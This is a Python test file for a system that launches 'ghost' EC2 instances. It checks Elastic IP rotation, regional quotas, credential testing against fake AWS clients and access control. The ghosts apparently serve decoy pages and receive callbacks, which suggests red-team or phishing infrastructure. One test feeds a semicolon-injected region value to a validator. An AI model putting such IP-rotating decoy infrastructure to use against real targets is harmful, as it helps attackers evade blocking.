check("...and cloud_has_eip true on a ghost with one",
      _ok and _ok[0].get("cloud_has_eip") is True, str(_ok and _ok[0].get("cloud_has_eip")))
rv = r["recover"]
check("the next cycle recovers: a fresh Elastic IP, nothing to release",
      rv["new"]["alloc"] and rv["bound"] == rv["new"]["iid"] and not rv["released"]
      and rv["ret"] == rv["new"]["ip"] and rv["new"]["src"] == "cloud-cycle", str(rv))
check("...the failure count and note reset", rv["new"]["failures"] == 0
      and rv["new"]["failed_at"] is None and rv["new"]["note"] is None, str(rv["new"]))
check("...and the quota is full again, not over", rv["addrs"] == 3, str(rv["addrs"]))
dd = r["d"]
check("a ghost with no EIP at a full quota: failures grow 1, 2",
      dd["fails"] == [1, 2], str(dd["fails"]))
check("...and its note is not re-stamped while the error is unchanged",
      dd["notes"][0] == dd["notes"][1] == dd["notes"][2]
      and dd["notes"][0].startswith(cloudaws.NO_EIP_QUOTA + " (since "), str(dd["notes"]))
check("...it is still running, still without an address",
      dd["snap"]["state"] == "running" and dd["snap"]["alloc"] is None, str(dd["snap"]))
do = r["d_other"]
check("a different error replaces the note and keeps counting",
      "UnauthorizedOperation" in (do["note"] or "") and do["failures"] == 3, str(do))
Q_IDS = r["ids"]


async def serialize_section():
    """Two cycles at once in one account. Same region: never overlapping.
    Different regions: they may (and, with a delay, do) -- which shows the
    measurement can see overlap at all."""
    out = {}
    A, _, C, _ = Q_IDS

    async def one(aid):
        async with SessionLocal() as s:
            _, acct = await _load(s, "CLOUD-Q")
            a = await s.get(Agent, aid)
            return await cloudaws.cycle_ip(s, a, acct, fleet=FakeFleet(QW))

    QW.delay = 0.2
    QW.max_inflight = 0
    ips = await asyncio.gather(one(A), one(C))
    out["same"] = {"max": QW.max_inflight, "ips": ips, "addrs": len(QW.addresses)}
    async with SessionLocal() as s:
        out["same_rows"] = [_snap(await s.get(Agent, i)) for i in (A, C)]
        c = await s.get(Agent, C)
        c.cloud_region = "us-west-2"
        await s.commit()
    QW.quota = None             # no slot contention in the control run
    QW.max_inflight = 0
    await asyncio.gather(one(A), one(C))
    out["diff"] = {"max": QW.max_inflight}
    QW.delay = 0.0
    QW.quota = 3
    async with SessionLocal() as s:
        c = await s.get(Agent, C)
        c.cloud_region = "us-east-1"
        await s.commit()
    return out


r = asyncio.run(serialize_section())
check("two cycles in one account and region never overlap at EC2",
      r["same"]["max"] == 1, str(r["same"]))
check("...both succeed by swap at the full quota, nothing leaked",
      all(x["state"] == "running" and x["alloc"] and x["failures"] == 0
          for x in r["same_rows"]) and r["same"]["addrs"] == 3, str(r["same_rows"]))
check("...while different regions are not serialized (the measurement sees overlap)",
      r["diff"]["max"] == 2, str(r["diff"]))

# Backoff: pure functions, driven by the columns the rotation loop reads.
I = timedelta(minutes=10)
check("backoff: the interval x 2^failures",
      [cloudaws.cycle_backoff(I, k) for k in range(5)]
      == [I, 2 * I, 4 * I, 8 * I, 16 * I])
check("...capped at four hours",
      cloudaws.cycle_backoff(I, 5) == timedelta(hours=4)
      and cloudaws.cycle_backoff(I, 500) == timedelta(hours=4))
_now = datetime.now(UTC)
_ok = Agent(name="x", cloud_ip_cycled_at=_now - timedelta(minutes=11),
            cloud_cycle_failures=0)
check("no failures: due an interval after the last cycle",
      cloudaws.cycle_due(_ok, I, _now)
      and not cloudaws.cycle_due(_ok, I, _now - timedelta(minutes=2)))
_bad = Agent(name="y", cloud_ip_cycled_at=_now - timedelta(hours=9),
             cloud_cycle_failures=3, cloud_cycle_failed_at=_now - timedelta(minutes=79))
check("three failures: not due 79 min after the last one (80 min wait)",
      not cloudaws.cycle_due(_bad, I, _now))
check("...due at 80", cloudaws.cycle_due(_bad, I, _now + timedelta(minutes=1)))
_bad.cloud_cycle_failures = 9
check("...and never longer than four hours",
      cloudaws.cycle_due(_bad, I, _bad.cloud_cycle_failed_at + timedelta(hours=4))
      and not cloudaws.cycle_due(_bad, I, _bad.cloud_cycle_failed_at
                                 + timedelta(hours=3, minutes=59)))
check("a never-cycled ghost is due", cloudaws.cycle_due(Agent(name="z"), I, _now))

# =====================================================================
print("\n== test access (sts get-caller-identity), against a fake ==")
from app.models import AuditEvent, User  # noqa: E402
from app.routers import cloud as cloud_router  # noqa: E402

GOOD_KEYS = {(AKID, SECRET2), ("AKID-UNSAVED-0001", "unsaved-secret-not-real-1234")}
STS_CALLS = []


class FakeSts:
    def __init__(self, akid, secret):
        self.k = (akid, secret)

    def get_caller_identity(self):
        STS_CALLS.append(self.k[0])
        if self.k not in GOOD_KEYS:
            raise FakeClientError("InvalidClientTokenId",
                                  "The security token included in the request is invalid.")
        return {"Account": "123456789012", "UserId": "AIDAFAKE" + self.k[0][-4:],
                "Arn": f"arn:aws:iam::123456789012:user/{self.k[0].lower()}"}


class FakeQuotas:
    def __init__(self, deny, applied=None):
        self.deny, self.applied = deny, applied
        self.history = []

    def get_service_quota(self, ServiceCode, QuotaCode):
        if self.deny:
            raise FakeClientError("AccessDeniedException", "not authorized")
        assert (ServiceCode, QuotaCode) == ("ec2", "L-0263D0A3")
        if self.applied is not None:
            return {"Quota": {"Value": float(self.applied)}}
        raise FakeClientError("NoSuchResourceException", "no applied quota")

    def get_aws_default_service_quota(self, ServiceCode, QuotaCode):
        return {"Quota": {"Value": 5.0}}

    def list_requested_service_quota_change_history_by_quota(self, ServiceCode,
                                                            QuotaCode):
        return {"RequestedQuotas": list(self.history)}

    def request_service_quota_increase(self, ServiceCode, QuotaCode, DesiredValue):
        self.history.append({"Status": "PENDING", "DesiredValue": DesiredValue})


QUOTA_DENY = [False]
QUOTA_APPLIED = [None]
EC2_DENY = [False]


class DeniedEc2:
    def describe_addresses(self, **kw):
        raise FakeClientError("UnauthorizedOperation", "not authorized")


def fake_client(service, akid, secret, region):
    if service == "sts":
        return FakeSts(akid, secret)
    if service == "service-quotas":
        return FakeQuotas(QUOTA_DENY[0], QUOTA_APPLIED[0])
    if service == "ec2":
        return DeniedEc2() if EC2_DENY[0] else FakeEc2(AWS, [])
    raise AssertionError(service)


PROBES = []


async def fake_probe(url, insecure):
    PROBES.append((url, insecure))
    return {"server_reachable": True, "server_error": None, "server_status": 401,
            "cert_verifies": False}


def fake_request(headers=None):
    """A Starlette Request as uvicorn would build one behind nginx: plain
    http on the loopback, with whatever forwarded headers are given."""
    from starlette.requests import Request
    return Request({
        "type": "http", "scheme": "http", "method": "POST", "path": "/",
        "root_path": "", "query_string": b"", "server": ("127.0.0.1", 8000),
        "headers": [(k.lower().encode(), v.encode())
                    for k, v in (headers or {}).items()]})


async def access_section():
    out = {}
    real = cloudaws.aws_client
    real_probe = cloudaws.probe_server
    cloudaws.aws_client = fake_client
    cloudaws.probe_server = fake_probe
    try:
        async with SessionLocal() as s:
            pr, acct = await _load(s)
            root = (await s.execute(select(User).where(User.username == "root"))).scalar_one()

            async def run(body, request=None):
                return await cloud_router.test_access(
                    request or fake_request(), body, project=pr.code, pr=pr,
                    user=root, session=s)

            out["stored"] = await run(None)
            QUOTA_DENY[0] = True
            out["stored_denied"] = await run(cloud_router.CloudTestIn())
            QUOTA_DENY[0] = False
            out["unsaved"] = await run(cloud_router.CloudTestIn(
                access_key_id="AKID-UNSAVED-0001",
                secret_key="unsaved-secret-not-real-1234", region="us-east-2"))
            out["bad"] = await run(cloud_router.CloudTestIn(
                access_key_id="AKID-WRONG-0001", secret_key="wrong-secret-not-real-5678"))
            out["audit"] = [e.detail for e in (await s.execute(select(AuditEvent).where(
                AuditEvent.action == "cloud.test"))).scalars()]
            out["stored_unchanged"] = (await s.get(CloudAccount, acct.id)).access_key_id
            out["probes"] = list(PROBES)

            # Blank server_url: the guessed http:// URL is reported as
            # the problem and NOT probed; behind the proxy it is https
            # and is probed with the account's own TLS setting.
            acct.server_url = None
            acct.ghost_insecure = True
            await s.commit()
            del PROBES[:]
            out["guessed_http"] = await run(None)
            out["guessed_https"] = await run(None, fake_request(
                {"X-Forwarded-Proto": "https", "X-Forwarded-Host": "oddjob.acme.example"}))
            out["probes2"] = list(PROBES)
            acct.server_url = "https://oddjob.acme.example"
            acct.ghost_insecure = False
            await s.commit()

            # Elastic IP headroom, with the stored key.
            async def head():
                return await cloud_router.eip_headroom(project=pr.code, region=None,
                                                       pr=pr, session=s)
            out["h_default"] = await head()
            out["h_count"] = len(AWS.addresses)
            QUOTA_APPLIED[0] = 20
            out["h_applied"] = await head()
            QUOTA_APPLIED[0] = None
            QUOTA_DENY[0] = True
            out["h_assumed"] = await head()
            QUOTA_DENY[0] = False
            EC2_DENY[0] = True
            out["h_nocount"] = await head()
            EC2_DENY[0] = False
            pr2 = (await s.execute(select(Project).where(Project.code == "CLOUD-2"))).scalar_one()
            try:
                await cloud_router.eip_headroom(project=pr2.code, region=None,
                                                pr=pr2, session=s)
                out["h_none"] = None
            except Exception as e:  # noqa: BLE001
                out["h_none"] = getattr(e, "status_code", repr(e))
    finally:
        cloudaws.aws_client = real
        cloudaws.probe_server = real_probe
    return out


r = asyncio.run(access_section())
sto = r["stored"]
check("stored credentials: ok with account and ARN",
      sto.get("ok") is True and sto.get("account") == "123456789012"
      and "arn:aws:iam::" in (sto.get("arn") or "") and sto.get("user_id")
      and sto.get("region") == "us-east-1", str(sto))
check("...and the EIP quota when readable (default quota, live count)",
      sto.get("eip_quota") == 5 and isinstance(sto.get("eip_in_use"), int)
      and sto.get("eip_room") == 5 - sto["eip_in_use"], str(sto))
sd = r["stored_denied"]
check("quota AccessDenied is a note, not a failure",
      sd.get("ok") is True and "quota not readable" in (sd.get("eip_note") or "")
      and "servicequotas:GetServiceQuota" in sd["eip_note"] and "eip_quota" not in sd, str(sd))
un = r["unsaved"]
check("unsaved values are tested as typed (key and region)",
      un.get("ok") is True and "akid-unsaved-0001" in (un.get("arn") or "")
      and un.get("region") == "us-east-2", str(un))
check("...without saving them", r["stored_unchanged"] == AKID)
bd = r["bad"]
check("bad credentials: ok false with the AWS error code",
      bd.get("ok") is False and bd.get("error_code") == "InvalidClientTokenId"
      and bd.get("message"), str(bd))
allout = json.dumps(r, default=str)
check("no secret in any response or audit line",
      all(x not in allout for x in (SECRET, SECRET2, "unsaved-secret-not-real-1234",
                                    "wrong-secret-not-real-5678")))
check("test access probes the server URL the ghosts would dial, TLS as they would",
      ("https://oddjob.acme.example", False) in r["probes"]
      and sto.get("server_url") == "https://oddjob.acme.example"
      and sto.get("server_url_explicit") is True and sto.get("ghost_insecure") is False
      and sto.get("server_reachable") is True and sto.get("cert_verifies") is False,
      f"{r['probes']} {sto}")
check("...even when AWS refused the key", bd.get("server_reachable") is True, str(bd))
gh = r["guessed_http"]
check("a guessed http:// URL is reported unreachable with the reason, not probed",
      gh.get("server_reachable") is False and "Server URL" in (gh.get("server_error") or "")
      and gh.get("server_url_explicit") is False
      and all(not u.startswith("http://") for u, _ in r["probes2"]), f"{gh} {r['probes2']}")
gs = r["guessed_https"]
check("behind the proxy the guess is https and is probed with ghost_insecure",
      gs.get("server_url") == "https://oddjob.acme.example"
      and r["probes2"] == [("https://oddjob.acme.example", True)]
      and gs.get("ghost_insecure") is True, f"{gs} {r['probes2']}")
check("every test is audited", len(r["audit"]) >= 4 and any("refused" in d for d in r["audit"]),
      str(r["audit"]))
hd, n_in = r["h_default"], r["h_count"]
check("headroom: AWS-default quota, every address in the region counted",
      hd == {"region": "us-east-1", "in_use": n_in, "quota": 5, "quota_source": "default",
             "free": max(5 - n_in, 0), "note": None}, f"{hd} n={n_in}")
ha = r["h_applied"]
check("...an applied quota is used and said to be applied",
      ha["quota"] == 20 and ha["quota_source"] == "applied"
      and ha["free"] == max(20 - n_in, 0), str(ha))
hs = r["h_assumed"]
check("...an unreadable quota assumes the AWS default of 5, and says so",
      hs["quota"] == 5 and hs["quota_source"] == "assumed"
      and "quota not readable" in (hs["note"] or "") and hs["in_use"] == n_in, str(hs))
hn = r["h_nocount"]
check("...addresses that cannot be counted are unknown, not zero",
      hn["in_use"] is None and hn["free"] is None and hn["note"], str(hn))
check("...and no account is 409", r["h_none"] == 409, str(r["h_none"]))
for who, tok in (("user", bob), ("readonly", carol)):
    st, _ = call("/api/ghosts/cloud/eip-headroom?project=CLOUD-1", token=tok)
    check(f"{who} cannot read the headroom", st == 403, f"status={st}")
st, _ = call("/api/ghosts/cloud/test?project=CLOUD-2", "POST", {}, token=admin)
check("test with nothing to test is 409 (before any AWS call)", st == 409, f"status={st}")
for who, tok in (("user", bob), ("readonly", carol)):
    st, rr = call("/api/ghosts/cloud/test?project=CLOUD-1", "POST", {}, token=tok)
    check(f"{who} cannot test the account's access", st == 403, f"status={st}")
    check("...and the refusal carries no secret", SECRET2 not in json.dumps(rr, default=str))
st, _ = call("/api/ghosts/cloud/test?project=CLOUD-1", "POST", {}, token=dave)
check("a non-member cannot test it", st in (403, 404), f"status={st}")

# =====================================================================
print("\n== regions: every enabled region with its Elastic IP room ==")
call("/api/projects", "POST", {
    "code": "CLOUD-R", "name": "Regions",
    "members": [{"username": "bob", "role": "user"},
                {"username": "carol", "role": "viewer"}]}, token=admin)
st, _ = call("/api/ghosts/cloud?project=CLOUD-R", "PUT", {
    "access_key_id": AKID, "secret_key": SECRET, "region": "us-east-1",
    "max_instances": 50, "ami_id": "ami-pinned0001", "subnet_id": "subnet-0acme",
    "security_group_id": "sg-0acme", "key_name": "acme-key",
    "ghost_image": "example/ghost:test",
    "server_url": "https://oddjob.acme.example"}, token=admin)
check("regions project account saved", st == 200, f"status={st}")

# One fake world per region. us-west-2 is full; ap-south-1 cannot count its
# addresses; sa-east-1 does not answer in time; me-south-1 is not opted in.
RW = {"us-east-1": FakeAws(quota=5), "eu-west-1": FakeAws(quota=3),
      "us-west-2": FakeAws(quota=2), "ap-south-1": FakeAws(quota=5),
      "sa-east-1": FakeAws(quota=5)}
for _ in range(2):
    FakeEc2(RW["us-west-2"], []).allocate_address(TagSpecifications=[])
DESCRIBE_REGIONS = []
REGIONS_DENY = [False]
OPT = {"us-east-1": "opt-in-not-required", "eu-west-1": "opted-in",
       "us-west-2": "opt-in-not-required", "ap-south-1": "opt-in-not-required",
       "sa-east-1": "opt-in-not-required", "me-south-1": "not-opted-in"}


class RegionEc2(FakeEc2):
    def __init__(self, region):
        super().__init__(RW.get(region) or FakeAws(), [])
        self.region = region

    def describe_regions(self, AllRegions=False):
        DESCRIBE_REGIONS.append((self.region, AllRegions))
        if REGIONS_DENY[0]:
            raise FakeClientError("UnauthorizedOperation",
                                  "not authorized to perform ec2:DescribeRegions")
        return {"Regions": [{"RegionName": n, "OptInStatus": o} for n, o in OPT.items()]}

    def describe_addresses(self, AllocationIds=None, Filters=None):
        if self.region == "ap-south-1":
            raise FakeClientError("RequestLimitExceeded", "slow down (fake)")
        if self.region == "sa-east-1":
            time.sleep(1.5)
        return super().describe_addresses(AllocationIds, Filters)


def region_client(service, akid, secret, region):
    if service == "ec2":
        return RegionEc2(region)
    if service == "service-quotas":
        return WorldQuotas(RW.get(region) or FakeAws())
    raise AssertionError(service)


async def regions_section():
    from fastapi import HTTPException
    out = {}
    real = (cloudaws.aws_client, cloudaws.probe_server, cloudaws.fleet_for,
            cloudaws.REGIONS_TIMEOUT)
    fleets = []

    def fake_fleet_for(account, region=None):
        f = FakeFleet(RW[region or account.region], region=region or account.region)
        fleets.append(f)
        return f

    cloudaws.aws_client = region_client
    cloudaws.probe_server = fake_probe
    cloudaws.fleet_for = fake_fleet_for
    cloudaws.REGIONS_TIMEOUT = 0.5
    try:
        async with SessionLocal() as s:
            pr, acct = await _load(s, "CLOUD-R")
            root = (await s.execute(select(User).where(User.username == "root"))).scalar_one()
            cloudaws.invalidate_regions(acct.id)

            async def regions(fresh=False):
                return await cloud_router.regions(project=pr.code, fresh=fresh,
                                                  pr=pr, session=s)

            async def prov(n, region=None):
                try:
                    r = await cloud_router.provision(
                        cloud_router.ProvisionIn(count=n, region=region),
                        fake_request(), project=pr.code, pr=pr, user=root, session=s)
                    return 201, r
                except HTTPException as e:
                    return e.status_code, e.detail

            t0 = time.monotonic()
            out["first"] = await regions()
            out["first_secs"] = time.monotonic() - t0
            out["dr_1"] = len(DESCRIBE_REGIONS)
            out["second"] = await regions()
            out["dr_2"] = len(DESCRIBE_REGIONS)

            out["head_eu"] = await cloud_router.eip_headroom(
                project=pr.code, region="eu-west-1", pr=pr, session=s)

            # Launch in a region that is not the account's default.
            n0 = (await s.execute(select(func.count()).select_from(Agent))).scalar_one()
            out["eu"] = await prov(1, "eu-west-1")
            out["eu_fleets"] = [(f.region, list(f.calls)) for f in fleets]
            ids = [a["id"] for a in (out["eu"][1] or {}).get("agents", [])] \
                if out["eu"][0] == 201 else []
            out["eu_rows"] = [(a.cloud_region, a.cloud_state, a.cloud_instance_id)
                              for a in [await s.get(Agent, i) for i in ids]]
            out["eu_instances"] = sorted(RW["eu-west-1"].instances)
            out["after_prov"] = await regions()
            out["dr_3"] = len(DESCRIBE_REGIONS)

            # ...and one in the default region keeps the account's network.
            del fleets[:]
            out["home"] = await prov(1)
            out["home_fleets"] = [(f.region, list(f.calls)) for f in fleets]

            # Past the room: eu-west-1 has 3, one used -> 2 free; ask 3.
            del fleets[:]
            n1 = (await s.execute(select(func.count()).select_from(Agent))).scalar_one()
            out["over"] = await prov(3, "eu-west-1")
            out["over_calls"] = [names(f.calls) for f in fleets]
            out["over_rows"] = (await s.execute(
                select(func.count()).select_from(Agent))).scalar_one() - n1
            out["full"] = await prov(1, "us-west-2")
            out["not_enabled"] = await prov(1, "me-south-1")
            out["rows_total"] = (await s.execute(
                select(func.count()).select_from(Agent))).scalar_one() - n0

            # DescribeRegions refused: just the default region, said why.
            REGIONS_DENY[0] = True
            out["denied"] = await regions(fresh=True)
            REGIONS_DENY[0] = False

            # The quota unreadable: the AWS default of 5 still caps.
            try:
                await cloudaws.provision(s, pr, acct, 6, server_url="x",
                                         fleet=FakeFleet(FakeAws(), quotas=None))
                out["assumed"] = None
            except cloudaws.CapacityError as e:
                out["assumed"] = str(e)
            ok5 = await cloudaws.provision(s, pr, acct, 2, server_url="x",
                                           fleet=FakeFleet(FakeAws(), quotas=None))
            out["assumed_ok"] = [a.cloud_state for a in ok5]
    finally:
        (cloudaws.aws_client, cloudaws.probe_server, cloudaws.fleet_for,
         cloudaws.REGIONS_TIMEOUT) = real
    return out


r = asyncio.run(regions_section())
f1 = r["first"]
by = {x["region"]: x for x in f1["regions"]}
check("regions: enabled (and opted-in) regions are listed, not the opted-out one",
      sorted(by) == ["ap-south-1", "eu-west-1", "sa-east-1", "us-east-1", "us-west-2"]
      and f1["listed"] is True and f1["note"] is None
      and f1["default_region"] == "us-east-1", str(sorted(by)))
check("...asked with AllRegions=False, of the default region",
      DESCRIBE_REGIONS[0] == ("us-east-1", False), str(DESCRIBE_REGIONS[:1]))
check("...each with its headroom: eu-west-1 3 free of 3",
      by.get("eu-west-1", {}).get("free") == 3 and by["eu-west-1"]["quota"] == 3
      and by["eu-west-1"]["in_use"] == 0 and by["eu-west-1"]["quota_source"] == "applied"
      and "error" not in by["eu-west-1"], str(by.get("eu-west-1")))
check("...us-west-2 full: 0 free", by.get("us-west-2", {}).get("free") == 0
      and by["us-west-2"]["in_use"] == 2 and "error" not in by["us-west-2"],
      str(by.get("us-west-2")))
check("a region that errors carries `error`, and only that one",
      "RequestLimitExceeded" in (by.get("ap-south-1", {}).get("error") or "")
      and by["ap-south-1"].get("free") is None, str(by.get("ap-south-1")))
check("a region that does not answer in time is an error, not a wait",
      "no answer" in (by.get("sa-east-1", {}).get("error") or "")
      and r["first_secs"] < 1.4, f"{by.get('sa-east-1')} {r['first_secs']:.2f}s")
check("...while the others stand",
      all("error" not in by[x] for x in ("us-east-1", "eu-west-1", "us-west-2")))
check("the first read is not cached; the second is, with no new AWS call",
      f1["cached"] is False and r["second"]["cached"] is True
      and r["dr_2"] == r["dr_1"], f"{r['dr_1']} {r['dr_2']}")
check("eip-headroom takes ?region=",
      r["head_eu"]["region"] == "eu-west-1" and r["head_eu"]["quota"] == 3, str(r["head_eu"]))
st_, eu = r["eu"]
check("provision in a non-default region launches", st_ == 201
      and eu.get("launched") == 1 and eu.get("region") == "eu-west-1", f"{st_} {eu}")
check("...the agent row records that region",
      r["eu_rows"] and all(x[0] == "eu-west-1" and x[1] == "running" for x in r["eu_rows"]),
      str(r["eu_rows"]))
check("...and the instance is in that region's world",
      r["eu_rows"] and r["eu_rows"][0][2] in r["eu_instances"], str(r["eu_instances"]))
eu_calls = [c for reg, cs in r["eu_fleets"] for c in cs]
eu_launch = [c[1] for c in eu_calls if c[0] == "run_instances"]
check("...through a fleet for that region",
      {reg for reg, _ in r["eu_fleets"]} == {"eu-west-1"}, str([x[0] for x in r["eu_fleets"]]))
_eu_nic = eu_launch[0]["NetworkInterfaces"][0] if eu_launch else {}
_eu_groups = _eu_nic.get("Groups") or []
check("...in its default VPC: no subnet or key pair from the account",
      len(eu_launch) == 1 and "SubnetId" not in _eu_nic
      and "KeyName" not in eu_launch[0], str(eu_launch))
check("...but Oddjob's own inbound security group ensured in that region "
      "and attached, so the decoy page and callbacks are reachable",
      len(_eu_groups) == 1 and _eu_groups[0] in RW["eu-west-1"].sgs
      and RW["eu-west-1"].sgs[_eu_groups[0]]["name"] == cloudaws.GHOST_SG_NAME
      and RW["eu-west-1"].sgs[_eu_groups[0]]["perms"]
          == set(cloudaws.GHOST_INBOUND_PORTS),
      str([(g, RW["eu-west-1"].sgs.get(g)) for g in _eu_groups]))
check("...on that region's AMI (SSM), not the default region's pinned one",
      "get_parameter" in names(eu_calls) and eu_launch
      and eu_launch[0]["ImageId"] == "ami-resolved0001", str(eu_launch[:1]))
check("a provision drops the cached region list",
      r["after_prov"]["cached"] is False and r["dr_3"] == r["dr_2"] + 1
      and {x["region"]: x for x in r["after_prov"]["regions"]}["eu-west-1"]["free"] == 2,
      str(r["after_prov"])[:300])
st_, hm = r["home"]
home_launch = [c[1] for _, cs in r["home_fleets"] for c in cs if c[0] == "run_instances"]
check("provision in the default region keeps the account's subnet, group, key and AMI",
      st_ == 201 and hm.get("region") == "us-east-1" and len(home_launch) == 1
      and home_launch[0]["NetworkInterfaces"][0].get("SubnetId") == "subnet-0acme"
      and home_launch[0]["NetworkInterfaces"][0].get("Groups") == ["sg-0acme"]
      and home_launch[0].get("KeyName") == "acme-key"
      and home_launch[0]["ImageId"] == "ami-pinned0001", f"{st_} {home_launch}")

# ensure_ghost_sg directly: the inbound group a Ghost outside the home region
# needs, made once per region and reused, opening exactly the asked-for ports.
_sgw = FakeAws()
_sgcalls = []
_sgfleet = cloudaws.AwsFleet(region="ap-northeast-2",
                             ec2=FakeEc2(_sgw, _sgcalls), ssm=FakeSsm(_sgcalls))
_PORTS = (80, 443, 9443)
_gid1 = _sgfleet.ensure_ghost_sg(_PORTS)
check("ensure_ghost_sg: creates the named group in the region's default VPC",
      _gid1 in _sgw.sgs and _sgw.sgs[_gid1]["name"] == cloudaws.GHOST_SG_NAME
      and _sgw.sgs[_gid1]["vpc"] == "vpc-default", str(_sgw.sgs))
check("ensure_ghost_sg: opens exactly the asked-for ports to 0.0.0.0/0, tagged ours",
      _sgw.sgs[_gid1]["perms"] == set(_PORTS)
      and _sgw.sgs[_gid1]["tags"].get("oddjob") == "ghost", str(_sgw.sgs[_gid1]))
_c0 = len([c for c in _sgcalls if c[0] == "create_security_group"])
_a0 = len([c for c in _sgcalls if c[0] == "authorize_security_group_ingress"])
_gid2 = _sgfleet.ensure_ghost_sg(_PORTS)
check("ensure_ghost_sg: reuses the group (no second create, no re-authorize)",
      _gid2 == _gid1
      and len([c for c in _sgcalls if c[0] == "create_security_group"]) == _c0
      and len([c for c in _sgcalls
               if c[0] == "authorize_security_group_ingress"]) == _a0, str(_sgcalls))
_gid3 = _sgfleet.ensure_ghost_sg(_PORTS + (10000,))
check("ensure_ghost_sg: adds only the port the group is missing",
      _gid3 == _gid1 and _sgw.sgs[_gid1]["perms"] == set(_PORTS) | {10000}
      and _sgcalls[-1][0] == "authorize_security_group_ingress"
      and _sgcalls[-1][1]["ports"] == [10000], str(_sgcalls[-1]))
# A region with no default VPC gets one.
_sgw4 = FakeAws()
_sgw4.vpcs.clear()
_fleetd = cloudaws.AwsFleet(region="eu-north-1",
                            ec2=FakeEc2(_sgw4, []), ssm=FakeSsm([]))
_gid6 = _fleetd.ensure_ghost_sg((443,))
check("ensure_ghost_sg: creates the default VPC when the region has none",
      _sgw4.sgs[_gid6]["vpc"] == "vpc-default" and "vpc-default" in _sgw4.vpcs,
      str(_sgw4.vpcs))
# The quota increase is filed once, and only while the quota is short.
def _quota_fleet(q):
    return cloudaws.AwsFleet(region="eu-north-1", ec2=FakeEc2(FakeAws(), []),
                             ssm=FakeSsm([]), quotas=lambda: q)
_q = FakeQuotas(False)
_qf = _quota_fleet(_q)
check("ensure_eip_quota: asks for 20 once, not again on the next launch",
      _qf.ensure_eip_quota() is None and _qf.ensure_eip_quota() is None
      and [h["DesiredValue"] for h in _q.history] == [20.0], str(_q.history))
_q2 = FakeQuotas(False, applied=20)
check("ensure_eip_quota: asks for nothing when the quota is already there",
      _quota_fleet(_q2).ensure_eip_quota() is None and not _q2.history, str(_q2.history))

# InvalidGroup.Duplicate from create (another launch won the race) is success.
_sgw2 = FakeAws()
_fleetb = cloudaws.AwsFleet(region="ap-northeast-1",
                            ec2=FakeEc2(_sgw2, []), ssm=FakeSsm([]))
_racer = _fleetb._ec2.create_security_group(
    GroupName=cloudaws.GHOST_SG_NAME, Description="x", VpcId="vpc-default")["GroupId"]
check("_create_ghost_sg: a duplicate-group race resolves to the existing group",
      _fleetb._create_ghost_sg("vpc-default") == _racer, _racer)
# A subnet pins the group to that subnet's VPC, not the region default.
_sgw3 = FakeAws()
_sgw3.vpcs["vpc-custom"] = {"default": False}
_sgw3.subnets["subnet-xyz"] = "vpc-custom"
_fleetc = cloudaws.AwsFleet(region="us-east-1",
                            ec2=FakeEc2(_sgw3, []), ssm=FakeSsm([]))
_gid5 = _fleetc.ensure_ghost_sg((443,), subnet_id="subnet-xyz")
check("ensure_ghost_sg: a subnet pins the group to that subnet's VPC",
      _sgw3.sgs[_gid5]["vpc"] == "vpc-custom", str(_sgw3.sgs[_gid5]))
st_, d_ = r["over"]
check("count past the region's free Elastic IPs is 409, naming room and region",
      st_ == 409 and d_ == "only 2 Elastic IPs available in eu-west-1; request "
                           "fewer or raise the quota", f"{st_} {d_}")
check("...nothing launched, no row made",
      all("run_instances" not in c for c in r["over_calls"]) and r["over_rows"] == 0,
      f"{r['over_calls']} {r['over_rows']}")
st_, d_ = r["full"]
check("a full region is 409 'only 0'", st_ == 409
      and str(d_).startswith("only 0 Elastic IPs available in us-west-2"), f"{st_} {d_}")
st_, d_ = r["not_enabled"]
check("a region not enabled for the account is 400", st_ == 400
      and "me-south-1" in str(d_) and "not a region enabled" in str(d_), f"{st_} {d_}")
check("only the two successful provisions made rows", r["rows_total"] == 2,
      str(r["rows_total"]))
dn = r["denied"]
check("DescribeRegions denied: just the default region, with the note",
      dn["listed"] is False and dn["note"] == cloudaws.NO_DESCRIBE_REGIONS
      and [x["region"] for x in dn["regions"]] == ["us-east-1"]
      and dn["regions"][0].get("free") is not None, str(dn))
check("an unreadable quota still caps, at the assumed 5, and says so",
      (r["assumed"] or "").startswith("only 5 Elastic IPs available in us-east-1")
      and "AWS default of 5 is assumed" in r["assumed"], str(r["assumed"]))
check("...and within it a provision goes ahead", r["assumed_ok"] == ["running", "running"],
      str(r["assumed_ok"]))
check("capacity_refusal counts a provision in flight",
      cloudaws.capacity_refusal({"region": "eu-west-1", "free": 3, "quota": 3,
                                 "quota_source": "applied", "note": None}, 2, 2)
      == "only 1 Elastic IP available in eu-west-1; request fewer or raise the "
         "quota (2 held by a provision still in progress)")
check("...and refuses room it could not count",
      "cannot be confirmed" in (cloudaws.capacity_refusal(
          {"region": "eu-west-1", "free": None, "quota": 5, "quota_source": "assumed",
           "note": "quota not readable"}, 1) or ""))
for who, tok in (("user", bob), ("readonly", carol)):
    st, _ = call("/api/ghosts/cloud/regions?project=CLOUD-R", token=tok)
    check(f"{who} cannot list regions", st == 403, f"status={st}")
    st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-R", "POST",
                 {"count": 1, "region": "eu-west-1"}, token=tok)
    check(f"{who} cannot provision in a region", st == 403, f"status={st}")
st, _ = call("/api/ghosts/cloud/regions?project=CLOUD-R", token=dave)
check("a non-member cannot list regions", st in (403, 404), f"status={st}")
st, _ = call("/api/ghosts/cloud/provision?project=CLOUD-R", "POST",
             {"count": 1, "region": "not a region"}, token=admin)
check("a malformed region is 422", st == 422, f"status={st}")
st, _ = call("/api/ghosts/cloud/eip-headroom?project=CLOUD-R&region=x;y", token=admin)
check("...on eip-headroom too", st == 422, f"status={st}")
st, _ = call("/api/ghosts/cloud/regions?project=CLOUD-2", token=admin)
check("regions with no account anywhere is 409", st == 409, f"status={st}")


print("\n== cloud ghost routes check the role on the GHOST's project ==")
st, _ = call(f"/api/ghosts/cloud/{CLOUD_AID}/cycle", "POST", token=carol)
check("readonly cannot cycle (404, existence not disclosed)", st == 404, f"status={st}")
st, _ = call(f"/api/ghosts/cloud/{CLOUD_AID}/terminate", "POST", token=bob)
check("user cannot terminate", st == 404, f"status={st}")
st, _ = call(f"/api/ghosts/cloud/{CLOUD_AID}/cycle", "POST", token=dave)
check("a non-member cannot cycle", st == 404, f"status={st}")
check("those refusals touched nothing",
      q("SELECT cloud_state FROM agents WHERE id = %s", (CLOUD_AID,))[0][0] == "running")

# The manual IP hold is `user` on the project (like cycling): a viewer is
# refused, and the refusal writes no hold.
st, _ = call(f"/api/ghosts/{CLOUD_AID}/set-ip-hold?project=CLOUD-1", "POST", token=carol)
check("a viewer cannot set an IP hold", st == 403, f"status={st}")
